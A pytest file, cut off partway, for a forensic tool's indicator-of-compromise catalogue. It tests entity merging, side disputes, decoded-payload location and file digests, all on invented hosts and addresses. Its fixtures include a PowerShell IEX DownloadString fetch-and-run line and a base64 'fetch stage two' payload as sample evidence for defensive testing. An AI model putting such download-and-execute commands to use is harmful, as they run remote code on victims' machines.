"""The indicator catalogue's entity step: the typed rows of every finding
meet as one row per entity before any row is placed (one side, one use),
prose that repeats a typed value adds its finding and nothing else, a
transform of a copied value is placed where the evidence shows its input,
the digests of one file are one row, and an account on an outside realm
is hunted, not contained.

Invented fixtures only (CORP-WS01, CORP-WS02, CORP-WS05, jane.doe,
svc-sync, EXAMPLE, 10.0.0.x, 203.0.113.x, example.net, dates in 2031)."""
from __future__ import annotations

import csv
import io
import json
from pathlib import Path

import pytest

from core import indicators as I
from core.ioc_catalog import (_candidates, _merge_side, build_catalog, render_csv, render_markdown,
                              sighted_lists, typed_entities)
from tests.core.test_indicators import _call, _case_log, _table

INCIDENT = "# Case: CASE-A\n\n**Case ID:** CASE-A\n**System owner:** victim\n"
NEUTRAL = "# Case: CASE-A\n\n**Case ID:** CASE-A\n"
SUBJECT = "# Case: CASE-A\n\n**Case ID:** CASE-A\n**Engagement:** examination\n**System owner:** suspect\n"
MD5, SHA1, SHA256 = "0f" * 16, "1e" * 20, "2d" * 32
PARENT_MD5, PARENT_SHA256 = "3c" * 16, "4b" * 32


@pytest.fixture(autouse=True)
def _sighted(monkeypatch):
    monkeypatch.setenv("ATLAS_IOC_SIGHTED_CATALOG", "1")


def _sight(call, host="CORP-WS05", cited=True, located=True, **more):
    return {"call": call, "tool": "table_table_grep", "host": host, "cited": cited, "located": located,
            "first": "2031-03-01 08:12:00", "last": "2031-03-01 08:12:00", "rows": 1, **more}


def _row(value, kind="ip", side="attacker", sightings=(1,), **more):
    r = {"type": kind, "value": value, "side": side, **more}
    if sightings is not None:
        r["sightings"] = [_sight(s) if isinstance(s, int) else s for s in sightings]
    return r


def _case(tmp_path, nodes, brief=INCIDENT, named=None, links=None):
    d = tmp_path / "case"
    (d / ".atlas").mkdir(parents=True, exist_ok=True)
    (d / "CASE.md").write_text(brief, encoding="utf-8")
    graph = {"nodes": {}, "edges": []}
    for i, n in enumerate(nodes, start=1):
        n = dict(n)
        nid = n.pop("id", f"C{i:04d}")
        graph["nodes"][nid] = {"id": nid, "kind": "claim", "status": "new", "confidence": "LIKELY",
                               "host": "CORP-WS05", "input_call_ids": [i], "statement": "A finding.", **n}
    (d / ".atlas" / "claim_graph.json").write_text(json.dumps(graph), encoding="utf-8")
    if named is not None:
        (d / ".atlas" / "prose_sightings.json").write_text(json.dumps({"index_sources": 1, "values": named}))
    if links:
        (d / ".atlas" / "evidence_links.json").write_text(json.dumps({
            "entries": [{"label": h, "path": f"evidence/{h.lower()}", "kind": "folder"} for h in links],
            "hosts": list(links)}))
    return d


def _all(cat):
    return cat["iocs"] + cat["affected_assets"] + cat["review"] + cat["context"]


def _one(cat, value):
    rows = [r for r in _all(cat) if r["value"].lower() == value.lower()]
    assert len(rows) == 1, [(r["value"], r["side"]) for r in _all(cat)]
    return rows[0]


def _csv(cat):
    return list(csv.DictReader(io.StringIO(render_csv(cat))))


# ── one side per entity ──────────────────────────────────────────────────

def test_the_side_merge_table():
    assert _merge_side([("C1", "undetermined", True), ("C2", "victim", True)], home=False)[:3] == ("victim", False, [])
    assert _merge_side([("C1", "attacker", True), ("C2", "attacker", False)], home=False)[:3] == ("attacker", False, [])
    side, used, dispute, note = _merge_side([("C1", "attacker", True), ("C2", "victim", True)], home=True)
    assert (side, used, dispute) == ("victim", True, []) and "C1" in note and "C2" in note
    side, used, dispute, _note = _merge_side([("C1", "attacker", True), ("C2", "victim", True)], home=False)
    assert (side, used) == ("undetermined", False) and dispute == [["C1", "attacker"], ["C2", "victim"]]
    # A side stated only below LIKELY never disputes one stated at LIKELY or above.
    for strong, weak in (("victim", "attacker"), ("attacker", "victim")):
        side, used, dispute, note = _merge_side([("C1", weak, False), ("C2", strong, True)], home=True)
        assert (side, used, dispute) == (strong, False, []) and f"C1 states {weak} below LIKELY" in note
    # Within one tier a disagreement is a dispute, below LIKELY too.
    assert _merge_side([("C1", "attacker", False), ("C2", "victim", False)], home=False)[2]
    # On an own asset the own side, once stated, settles it; with no owner named there is none.
    assert _merge_side([("C1", "third_party", True), ("C2", "victim", True)], home=False, own="victim")[:3] == (
        "victim", False, [])
    assert _merge_side([("C1", "third_party", True), ("C2", "subject", True)], home=False, own="victim")[2]


def test_an_undetermined_row_yields_to_the_side_another_finding_states(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.5", side="undetermined")]},
                         {"indicators": [_row("10.0.0.5", side="victim", sightings=(2,))]}])
    cat = build_catalog(d)
    row = _one(cat, "10.0.0.5")
    assert row in cat["affected_assets"] and row["side"] == "victim" and row["claim_ids"] == ["C0001", "C0002"]
    assert row["count"] == 2 and [s["call"] for s in row["sightings"]] == [1, 2]
    md = render_markdown(cat, case_id="CASE-A")
    assert "Third-party services" not in md and "no use stated" not in md
    assert [r["value"] for r in _csv(cat)] == ["10.0.0.5"]


def test_attacker_and_victim_on_a_private_address_is_one_compromised_row(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.5", side="attacker")]},
                         {"indicators": [_row("10.0.0.5", side="victim", sightings=(2,))]}])
    cat = build_catalog(d)
    row = _one(cat, "10.0.0.5")
    assert row in cat["affected_assets"] and row["side"] == "victim" and row["compromised"] is True
    assert "C0001" in row["note"] and "C0002" in row["note"]
    # The uses of what the attacker held, never a block of the owner's own address.
    assert row["use"] == ["scope", "hunt"] and "used by the attacker" in row["why"]
    assert row["note"] in render_markdown(cat, case_id="CASE-A")


def test_a_row_re_sided_at_record_time_has_the_same_uses_as_a_merged_one(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("svc-sync", kind="account", side="victim", compromised=True,
                                              note="stated attacker, matches own asset svc-sync")]}])
    cat = build_catalog(d)
    row = _one(cat, "svc-sync")
    assert row["use"] == ["scope", "contain", "hunt"]
    assert "stated attacker, matches own asset svc-sync; also contain and hunt" in render_markdown(cat, case_id="CASE-A")
    # Contained on a cited or same-host sighting only, like an attacker row.
    far = _case(tmp_path / "far", [{"indicators": [_row(
        "svc-sync", kind="account", side="victim", compromised=True,
        sightings=(_sight(1, host="CORP-WS01", cited=False),))]}])
    assert _one(build_catalog(far), "svc-sync")["use"] == ["scope", "review", "hunt"]


def test_attacker_and_victim_on_an_outside_address_is_one_disputed_review_row(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="attacker")]},
                         {"indicators": [_row("203.0.113.9", side="victim",
                                              sightings=(_sight(2, host="CORP-WS01", cited=False),))]}])
    cat = build_catalog(d)
    row = _one(cat, "203.0.113.9")
    assert row["side"] == "undetermined" and row["use"] == ["review"]
    assert row["dispute"] == [["C0001", "attacker"], ["C0002", "victim"]]
    assert cat["by_use"].get("block") is None
    md = render_markdown(cat, case_id="CASE-A")
    assert "side disputed (C0001 attacker, C0002 victim)" in md and "## Block at the perimeter" not in md
    assert "Third-party services" not in md and "## Seen in this evidence, no use stated" in md
    assert [r["use"] for r in _csv(cat)] == ["review"]


def test_a_disputed_row_seen_only_elsewhere_keeps_its_mark(tmp_path):
    elsewhere = _sight(1, host="CORP-WS01", cited=False)
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="attacker", sightings=(elsewhere,))]},
                         {"indicators": [_row("203.0.113.9", side="victim", sightings=(elsewhere,))]}])
    cat = build_catalog(d)
    row = _one(cat, "203.0.113.9")
    assert row["standing"] == "elsewhere" and row["role_label"] and row["dispute"]
    assert "side disputed (C0001 attacker, C0002 victim)" in render_markdown(cat, case_id="CASE-A")


def test_the_tier_decides_before_a_dispute_in_both_directions(tmp_path):
    weak_attacker = _case(tmp_path / "a", [
        {"confidence": "SUSPECTED", "indicators": [_row("203.0.113.9", side="attacker")]},
        {"confidence": "CONFIRMED", "indicators": [_row("203.0.113.9", side="third_party", sightings=(2,))]}])
    row = _one(build_catalog(weak_attacker), "203.0.113.9")
    assert row["side"] == "third_party" and not row["dispute"] and "C0001 states attacker below LIKELY" in row["note"]
    weak_victim = _case(tmp_path / "b", [
        {"confidence": "CONFIRMED", "indicators": [_row("203.0.113.9", side="attacker")]},
        {"confidence": "SUSPECTED", "indicators": [_row("203.0.113.9", side="victim", sightings=(2,))]}])
    row = _one(build_catalog(weak_victim), "203.0.113.9")
    assert row["side"] == "attacker" and row["use"] == ["block"] and not row["dispute"]
    assert "C0002 states victim below LIKELY" in row["note"]


def test_incident_frame_an_own_asset_typed_before_its_binding_is_the_owners(tmp_path):
    # CORP-WS05 is an own host (a finding's host); the rows were stored as typed.
    d = _case(tmp_path, [{"indicators": [_row("CORP-WS05", kind="host", side="attacker")]},
                         {"indicators": [_row("CORP-WS05", kind="host", side="undetermined", sightings=(2,))]}])
    row = _one(build_catalog(d), "CORP-WS05")
    assert row["side"] == "victim" and row["compromised"] is True and row["use"] == ["scope", "hunt"]
    assert "stated attacker, matches own asset" in row["note"] and "(C0001)" in row["note"]
    alone = _case(tmp_path / "u", [{"indicators": [_row("CORP-WS05", kind="host", side="undetermined")]}])
    row = _one(build_catalog(alone), "CORP-WS05")
    assert row["side"] == "victim" and row["compromised"] is False and row["use"] == ["scope"]
    # A finding that states the own side settles an own asset; another side is noted, not a dispute.
    mixed = _case(tmp_path / "m", [{"indicators": [_row("CORP-WS05", kind="host", side="third_party")]},
                                   {"indicators": [_row("CORP-WS05", kind="host", side="victim", sightings=(2,))]}])
    cat = build_catalog(mixed)
    row = _one(cat, "CORP-WS05")
    assert row in cat["affected_assets"] and row["side"] == "victim" and not row["dispute"]
    assert "C0001 states third_party for an own asset, not taken" in row["note"]


def test_neutral_frame_a_stated_victim_stays_the_victim(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("CORP-WS05", kind="host", side="attacker")]},
                         {"indicators": [_row("CORP-WS05", kind="host", side="victim", sightings=(2,))]}],
              brief=NEUTRAL)
    cat = build_catalog(d)
    assert cat["frame"] == "neutral"
    row = _one(cat, "CORP-WS05")
    assert row["side"] == "victim" and not row["dispute"] and row["use"] == ["scope"]


def test_subject_frame_an_attacker_row_on_the_device_is_the_subjects_and_other_pairs_dispute(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("CORP-WS05", kind="host", side="attacker"),
                                         _row("jane.doe@example.net", kind="email", side="subject")]},
                         {"indicators": [_row("CORP-WS05", kind="host", side="subject", sightings=(2,)),
                                         _row("jane.doe@example.net", kind="email", side="victim", sightings=(2,))]}],
              brief=SUBJECT)
    cat = build_catalog(d)
    assert cat["frame"] == "subject"
    assert _one(cat, "CORP-WS05")["side"] == "subject" and not _one(cat, "CORP-WS05")["dispute"]
    mail = _one(cat, "jane.doe@example.net")
    assert mail["side"] == "undetermined" and mail["dispute"] and mail["use"] == ["review"]


def test_prose_elsewhere_never_changes_what_a_typed_row_states(tmp_path):
    d = _case(tmp_path, [
        {"indicators": [_row("jane.doe", kind="account", side="victim")]},
        {"statement": "The attacker used the stolen account jane.doe to exfiltrate the archive.",
         "host": "CORP-WS01"}], named={})
    cat = build_catalog(d)
    row = _one(cat, "jane.doe")
    assert row["side"] == "victim" and row["role"] == "affected_asset" and row["use"] == ["scope"]
    assert row["why"] == ["stated by the analyst"]
    # The repeat adds its finding and the count, and no host.
    assert row["claim_ids"] == ["C0001", "C0002"] and row["count"] == 2 and "CORP-WS01" not in row["hosts"]


def test_a_repeat_in_prose_does_not_lift_a_row_seen_elsewhere(tmp_path):
    """The host of a belief that only repeats a value is no sighting: a
    block row seen on another host stays a review row."""
    d = _case(tmp_path, [
        {"indicators": [_row("203.0.113.9", sightings=(_sight(7, host="CORP-WS01", cited=False),))]},
        {"statement": "The implant on CORP-WS01 beaconed to the attacker address 203.0.113.9.",
         "host": "CORP-WS01"}], named={})
    row = _one(build_catalog(d), "203.0.113.9")
    assert row["standing"] == "elsewhere" and row["use"] == ["review"] and row["claim_ids"] == ["C0001", "C0002"]


def test_seen_rows_without_a_use_stand_under_their_own_heading(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="undetermined"),
                                         _row("files.example.net", kind="domain", side="third_party")]}])
    cat = build_catalog(d)
    lists = sighted_lists(cat)
    assert [r["value"] for r in lists["no_use"]] == ["203.0.113.9"]
    assert [r["value"] for r in lists["third_party"]] == ["files.example.net"]
    md = render_markdown(cat, case_id="CASE-A")
    third = md.split("## Third-party services")[1].split("##")[0]
    unstated = md.split("## Seen in this evidence, no use stated (review before use)")[1].split("##")[0]
    assert "files.example.net" in third and "203.0.113.9" not in third
    assert "203.0.113.9" in unstated and "files.example.net" not in unstated


def test_the_legacy_list_keeps_the_third_party_heading_for_third_parties(tmp_path, monkeypatch):
    monkeypatch.setenv("ATLAS_IOC_SIGHTED_CATALOG", "0")
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="undetermined", sightings=None),
                                         _row("files.example.net", kind="domain", side="third_party",
                                              sightings=None)]}])
    md = render_markdown(build_catalog(d), case_id="CASE-A")
    assert "203.0.113.9" not in md.split("## Third-party identifiers")[1].split("##")[0]
    assert "203.0.113.9" in md.split("## Seen in this evidence, no use stated")[1]


def test_the_scope_count_is_the_exported_scope_rows_in_the_file_and_the_report(tmp_path):
    from core.report_assemble import _sighted_indicator_lines
    d = _case(tmp_path, [{"indicators": [_row("CORP-WS05", kind="host", side="victim"),
                                         _row("10.0.0.9", side="attacker"),
                                         _row("10.0.0.7", side="victim", sightings=())]}])
    cat = build_catalog(d)
    exported = [r for r in _csv(cat) if "scope" in r["use"].split()]
    assert sorted(r["value"] for r in exported) == ["10.0.0.9", "CORP-WS05"]
    assert len(sighted_lists(cat)["scope"]) == 2
    assert "(0 block, 1 hunt, 2 scope)" in render_markdown(cat, case_id="CASE-A")
    assert "1 hunt, 2 scope," in _sighted_indicator_lines(cat, "en", "", "")[-1]


def test_the_report_names_a_disputed_value(tmp_path):
    from core.report_assemble import _Refs, _sighted_indicator_lines
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="attacker")]},
                         {"indicators": [_row("203.0.113.9", side="victim", sightings=(2,))]}])
    cat = build_catalog(d)
    # Each finding as the report numbers it; one the report does not number
    # leaves its side alone, as the block table drops such an id.
    refs = _Refs(None, shown={"C0001": "F-001"})
    for language, word in (("en", "disputed"), ("de", "strittig")):
        line = _sighted_indicator_lines(cat, language, "", "", refs)[-1]
        assert word in line and "203.0.113.9 (F-001 attacker, victim)" in line and "C000" not in line
    # A host report names a disputed value found or seen on its host only.
    assert "203.0.113.9" in _sighted_indicator_lines(cat, "en", "host", "CORP-WS05", refs)[-1]
    assert "disputed" not in " ".join(_sighted_indicator_lines(cat, "en", "host", "CORP-WS01", refs))
    calm = build_catalog(_case(tmp_path / "calm", [{"indicators": [_row("203.0.113.9")]}]))
    assert "disputed" not in " ".join(_sighted_indicator_lines(calm, "en", "", ""))


# ── one account, two spellings ───────────────────────────────────────────

def test_a_bare_account_name_joins_its_single_qualified_form(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("EXAMPLE\\svc-sync", kind="account")]},
                         {"indicators": [_row("svc-sync", kind="account", sightings=(2,))]}])
    cat = build_catalog(d)
    row = _one(cat, "EXAMPLE\\svc-sync")
    assert not [r for r in _all(cat) if r["value"].lower() == "svc-sync"]
    assert row["claim_ids"] == ["C0001", "C0002"] and row["use"] == ["contain", "hunt"]
    ents = typed_entities(d)
    assert ents.of("account", "svc-sync") is ents.of("account", "example\\svc-sync")


def test_a_bare_name_seen_on_another_host_stays_apart_from_a_local_account(tmp_path):
    d = _case(tmp_path, [
        {"host": "CORP-WS01", "indicators": [_row("CORP-WS01\\svc-sync", kind="account",
                                                  sightings=(_sight(1, host="CORP-WS01"),))]},
        {"host": "CORP-WS02", "indicators": [_row("svc-sync", kind="account",
                                                  sightings=(_sight(2, host="CORP-WS02"),))]}],
        links=["CORP-WS01", "CORP-WS02"])
    values = sorted(r["value"] for r in _all(build_catalog(d)) if r["category"] == "account")
    assert values == ["CORP-WS01\\svc-sync", "svc-sync"]
    same = _case(tmp_path / "same", [
        {"host": "CORP-WS01", "indicators": [_row("CORP-WS01\\svc-sync", kind="account",
                                                  sightings=(_sight(1, host="CORP-WS01"),))]},
        {"host": "CORP-WS01", "indicators": [_row("svc-sync", kind="account",
                                                  sightings=(_sight(2, host="CORP-WS01"),))]}],
        links=["CORP-WS01", "CORP-WS02"])
    assert [r["value"] for r in _all(build_catalog(same)) if r["category"] == "account"] == ["CORP-WS01\\svc-sync"]


def test_a_bare_name_whose_side_disputes_the_qualified_form_stays_apart(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("EXAMPLE\\svc-sync", kind="account", side="attacker")]},
                         {"indicators": [_row("svc-sync", kind="account", side="third_party", sightings=(2,))]}])
    assert len([r for r in _all(build_catalog(d)) if r["category"] == "account"]) == 2


# ── a URL is one value ───────────────────────────────────────────────────

def test_a_typed_url_named_again_with_its_host_is_one_row(tmp_path):
    url = "https://files.example.net/drop/a.zip"
    d = _case(tmp_path, [
        {"statement": f"The archive was uploaded to {url}.", "indicators": [_row(url, kind="url")]},
        {"id": "R0001", "kind": "recommendation",
         "statement": f"Block {url} and the host files.example.net at the proxy."},
        {"statement": "The upload to files.example.net ran for an hour.", "host": "CORP-WS01"}], named={})
    cat = build_catalog(d)
    assert [r["value"] for r in _all(cat) if "example.net" in r["value"]] == [url]
    row = _one(cat, url)
    assert row["category"] == "url" and row["use"] == ["block"] and row["claim_ids"] == ["C0001", "R0001", "C0003"]


def test_a_prose_url_is_a_url_in_every_frame(tmp_path):
    url = "https://files.example.net/drop/a.zip"
    assert _candidates(f"The archive went to {url}.", set()) == [("url", url)]
    for name, brief in (("n", NEUTRAL), ("s", SUBJECT), ("i", INCIDENT)):
        d = _case(tmp_path / name, [{"statement": f"The attacker exfiltrated the archive to {url}."}],
                  brief=brief, named={f"url|{url}": [_sight(1)]})
        rows = [r for r in _all(build_catalog(d)) if "example.net" in r["value"]]
        assert [(r["category"], r["value"]) for r in rows] == [("url", url)], name


def test_an_own_domain_url_beside_attack_wording_is_an_affected_asset(tmp_path):
    d = _case(tmp_path, [{"statement": "The operator opened http://intranet.corp.local/login from CORP-WS05 and "
                                       "the attacker fetched http://203.0.113.7/stage2.ps1."}], named={})
    cat = build_catalog(d)
    row = _one(cat, "http://intranet.corp.local/login")
    assert row in cat["affected_assets"] and row["category"] == "url"
    assert not [r for r in _all(cat) if r["value"].lower() == "intranet.corp.local"]
    assert _one(cat, "http://203.0.113.7/stage2.ps1")["category"] == "url"


# ── a transform is where its input is shown ──────────────────────────────

PAYLOAD = "Y29ubmVjdCAyMDMuMC4xMTMuOSBhbmQgZmV0Y2ggc3RhZ2UgdHdvIG5vdw=="


def _links(case, *hosts, kind="folder"):
    (case / ".atlas" / "evidence_links.json").write_text(json.dumps({
        "entries": [{"label": h, "path": f"evidence/{h.lower()}", "kind": kind} for h in hosts],
        "hosts": list(hosts)}))


def _source(case, l, payload, host="CORP-WS01", stamp="2031-03-04 10:16:00", spill=False):
    """A table read of a host's parsed log whose row holds the payload; a
    large result stands in its spill file, as the trace keeps it."""
    rel = f"analysis/{host.lower()}/ps.csv"
    _table(case, rel)
    result = json.dumps({"path": rel, "hits": [
        {"TimeCreated": stamp, "Computer": host, "CommandLine": f"run -enc {payload}"}]})
    path = None
    if spill:
        path = case / "analysis" / "tool-output" / f"grep-{len(payload)}.json"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(result)
    return _call(l, "<py>:table_table_grep", "" if spill else result, args={"pattern": "run -enc", "path": rel},
                 spill=path)


def _decode(l, payload, shown="connect 203.0.113.9 and fetch stage two now", tool="deob_decode_chain"):
    return _call(l, f"<py>:{tool}", json.dumps({"success": True, "result": shown}),
                 args={"data": payload, "operations": ["base64"]})


ADDRESS = [{"type": "ip", "value": "203.0.113.9", "side": "attacker"}]


def test_a_decoded_value_is_located_where_the_evidence_shows_the_input(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    source = _source(case, l, PAYLOAD)
    decode = _decode(l, PAYLOAD)
    kept = I.validate(ADDRESS, call_ids=[decode], case_dir=str(case), host="CORP-WS01")["kept"]
    s = kept[0]["sightings"][0]
    assert s["call"] == decode and s["cited"] is True and s["located"] is True and s["host"] == "CORP-WS01"
    assert s["by"] == "input" and s["via"] == [source] and s["via_hosts"] == ["CORP-WS01"]
    # The time is the source row's, not anything the decoded text holds.
    assert s["first"] == s["last"] == "2031-03-04 10:16:00" and kept[0]["first_seen"] == "2031-03-04 10:16:00"
    assert f"call {decode} on CORP-WS01" in I.seen_text(kept[0])
    assert f"its input is shown by call {source}" in I.seen_text(kept[0])
    assert "location unresolved" not in I.seen_text(kept[0])
    (case / "CASE.md").write_text(INCIDENT, encoding="utf-8")
    (case / ".atlas" / "claim_graph.json").write_text(json.dumps({"nodes": {"C0001": {
        "id": "C0001", "kind": "claim", "status": "new", "confidence": "LIKELY", "host": "CORP-WS01",
        "statement": "The encoded command connects out.", "input_call_ids": [decode],
        "indicators": kept}}, "edges": []}))
    cat = build_catalog(case)
    row = _one(cat, "203.0.113.9")
    assert row["standing"] == "cited" and row["use"] == ["block"]
    assert [r["use"] for r in _csv(cat) if r["value"] == "203.0.113.9"] == ["block"]
    assert f"its input is shown by call {source}" in render_markdown(cat, case_id="CASE-A")


def test_a_transform_without_a_shown_input_or_with_a_short_one_stays_unlocated(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    nowhere = _decode(l, PAYLOAD)
    s = I.validate(ADDRESS, call_ids=[nowhere], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"][0]
    assert s["located"] is False and s["host"] == "" and "via" not in s
    short = "Y29ubmVjdCAyMDMuMC4x"                       # 20 characters: too common a string to follow
    _source(case, l, short)
    cid = _decode(l, short)
    s = I.validate(ADDRESS, call_ids=[cid], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"]
    assert [x for x in s if x["call"] == cid][0]["located"] is False


def test_a_filter_whose_pattern_stands_in_an_evidence_row_is_not_a_transform(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    _source(case, l, PAYLOAD)
    query = _call(l, "<py>:table_table_query", json.dumps({"rows": [{"dst": "203.0.113.9", "n": 3}]}),
                  args={"table_id": "t7", "sql": f"select dst, count(*) n from t where cmd like '%{PAYLOAD}%'"})
    search = _call(l, "<py>:search_search_evidence", json.dumps({"results": [{"text": "to 203.0.113.9", "n": 2}]}),
                   args={"query": PAYLOAD})
    for cid in (query, search):
        s = I.validate(ADDRESS, call_ids=[cid], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"]
        mine = [x for x in s if x["call"] == cid][0]
        assert mine["located"] is False and mine["host"] == "" and "via" not in mine, cid


def test_a_long_or_quoted_input_is_confirmed_on_the_whole_row(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    long_input = "QUJD" * 2300                                         # 9200 characters
    source = _source(case, l, long_input, spill=True)
    cid = _decode(l, long_input)
    s = I.validate(ADDRESS, call_ids=[cid], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"][0]
    assert s["via"] == [source] and s["host"] == "CORP-WS01"
    # A near miss over the same head is no source: the whole input is confirmed.
    other = _decode(l, long_input[:-4] + "WFla")
    s = I.validate(ADDRESS, call_ids=[other], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"]
    assert [x for x in s if x["call"] == other][0]["located"] is False
    # A quoted command line, and the head a cut trace record still shows.
    quoted = 'powershell -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString(\'x\')"'
    source = _source(case, l, quoted)
    whole = _call(l, "<py>:deob_powershell_decode", json.dumps({"success": True, "result": "to 203.0.113.9 now"}),
                  args={"command_line": quoted})
    cut = l.record_tool_call("<py>:deob_powershell_decode", True, False, 0, 0,
                             stdout_excerpt=json.dumps({"success": True, "result": "to 203.0.113.9 now"}))
    l.annotate_tool_call(cut, args=json.dumps({"command_line": quoted + " -Tail " + "x" * 40})[:len(quoted) + 16])
    for cid in (whole, cut):
        s = I.validate(ADDRESS, call_ids=[cid], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"]
        assert [x for x in s if x["call"] == cid][0].get("via") == [source], cid


def test_an_indexed_source_is_found_through_the_index_by_the_head_of_the_input(tmp_path, monkeypatch):
    """An encoded blob is one long token: the index is asked for the head
    as a prefix, and the row is confirmed on the output read in full."""
    from core import evidence_index as ei
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    blob = "QUJD" * 2300
    filler = "".join(f"2031-03-04 10:{i % 60:02d}:00 CORP-WS01 service heartbeat {i}\n" for i in range(200))
    for payload in (blob, 'cmd /c "echo ' + PAYLOAD + '" | decode -x'):
        source = _source(case, l, payload, spill=True)
        entry = l.index().by_call_id[source]
        ei.index_output(call_id=source, tool="table_table_grep", text=filler + Path(entry["stdout_file"]).read_text())
        decoy = _call(l, "<py>:table_table_grep", json.dumps({"hits": [{"Computer": "CORP-WS01", "n": 1}]}),
                      args={"pattern": "heartbeat", "path": "analysis/corp-ws01/ps.csv"})
        ei.index_output(call_id=decoy, tool="table_table_grep", text=filler)
        assert {source, decoy} <= ei.indexed_call_ids()
        cid = _call(l, "<py>:deob_powershell_decode", json.dumps({"success": True, "result": "to 203.0.113.9 now"}),
                    args={"command_line": payload})
        s = I.validate(ADDRESS, call_ids=[cid], case_dir=str(case), host="CORP-WS01")["kept"][0]["sightings"]
        assert [x for x in s if x["call"] == cid][0].get("via") == [source], payload[:20]
    assert I._head_query("run -enc Y29ubmVj") == "run enc Y29ubmVj*" and I._head_query("a AND b") == "a b*"


def test_every_source_host_reaches_the_row_and_another_transform_is_no_source(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01", "CORP-WS02")
    first = _decode(l, PAYLOAD)
    echo = _call(l, "<py>:deob_decode_chain", json.dumps({"success": True, "input": PAYLOAD, "result": "noise"}),
                 args={"data": PAYLOAD, "operations": ["hex"]})
    s = I.validate(ADDRESS, call_ids=[first], case_dir=str(case), host="CORP-WS02")["kept"][0]["sightings"][0]
    assert s["located"] is False and "via" not in s            # the other transform shows the input, places nothing
    # A source that arrives later is found: the kept answer does not outlive the run's next call.
    a = _source(case, l, PAYLOAD, host="CORP-WS01", stamp="2031-03-04 10:16:00")
    b = _source(case, l, PAYLOAD, host="CORP-WS02", stamp="2031-03-05 09:00:00")
    s = I.validate(ADDRESS, call_ids=[first], case_dir=str(case), host="CORP-WS02")["kept"][0]["sightings"][0]
    assert s["via"] == [a, b] and s["via_hosts"] == ["CORP-WS01", "CORP-WS02"] and echo not in s["via"]
    assert s["host"] == "CORP-WS02"                            # the finding's host first among several
    assert (s["first"], s["last"]) == ("2031-03-04 10:16:00", "2031-03-05 09:00:00")
    from core.ioc_catalog import standing_of
    assert standing_of([dict(s, cited=False, host="CORP-WS02")], ["CORP-WS01"]) == "same_host"


# ── the digests of one file ──────────────────────────────────────────────

def _hash_call(case, l, record, rel="analysis/corp-ws01/hashes.csv"):
    _table(case, rel)
    return _call(l, "<py>:table_table_grep", json.dumps({"path": rel, "hits": [record]}),
                 args={"pattern": "svc-upd", "path": rel})


def test_the_digests_of_one_record_are_one_row_and_one_csv_line_each(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    cid = _hash_call(case, l, {"Computer": "CORP-WS01", "Name": "svc-upd.exe", "MD5": MD5, "SHA-1": SHA1.upper(),
                               "sha256": SHA256})
    kept = I.validate([{"type": "hash", "value": SHA256, "side": "attacker"}], call_ids=[cid],
                      case_dir=str(case), host="CORP-WS01")["kept"]
    assert kept[0]["sightings"][0]["digests"] == {"md5": MD5, "sha1": SHA1}
    (case / "CASE.md").write_text(INCIDENT, encoding="utf-8")
    (case / ".atlas" / "claim_graph.json").write_text(json.dumps({"nodes": {
        "C0001": {"id": "C0001", "kind": "claim", "status": "new", "confidence": "LIKELY", "host": "CORP-WS01",
                  "statement": "svc-upd.exe is the dropper.", "input_call_ids": [cid], "indicators": kept},
        "C0002": {"id": "C0002", "kind": "claim", "status": "new", "confidence": "LIKELY", "host": "CORP-WS01",
                  "statement": f"The attacker dropped the malicious file with MD5 {MD5} again.",
                  "input_call_ids": [cid]}}, "edges": []}))
    (case / ".atlas" / "prose_sightings.json").write_text(json.dumps({"index_sources": 1, "values": {}}))
    cat = build_catalog(case)
    hashes = [r for r in _all(cat) if r["category"] == "hash"]
    assert [r["value"] for r in hashes] == [SHA256] and hashes[0]["digests"] == [MD5, SHA1]
    assert hashes[0]["claim_ids"] == ["C0001", "C0002"]          # the prose MD5 repeats the row
    lines = [r for r in _csv(cat) if r["type"] == "hash"]
    assert [r["value"] for r in lines] == [SHA256, MD5, SHA1] and {r["use"] for r in lines} == {"hunt"}
    assert f"(same file: MD5 {MD5}, SHA-1 {SHA1})" in render_markdown(cat, case_id="CASE-A")


def test_only_a_digest_under_its_own_algorithms_label_is_a_sibling(tmp_path, monkeypatch):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")

    def digests(value, record, rel):
        cid = _hash_call(case, l, record, rel)
        kept = I.validate([{"type": "hash", "value": value, "side": "attacker"}], call_ids=[cid],
                          case_dir=str(case), host="CORP-WS01")["kept"]
        return [s for s in kept[0]["sightings"] if s["call"] == cid][0].get("digests")
    # An import hash has the length of an MD5 and is no digest of the file.
    assert digests(SHA256, {"Computer": "CORP-WS01", "SHA256": SHA256, "IMPHASH": MD5}, "analysis/a/1.csv") is None
    family = {"Computer": "CORP-WS01", "SHA256": "5a" * 32, "MD5": "6b" * 16,
              "ParentSHA256": PARENT_SHA256, "ParentMD5": PARENT_MD5}
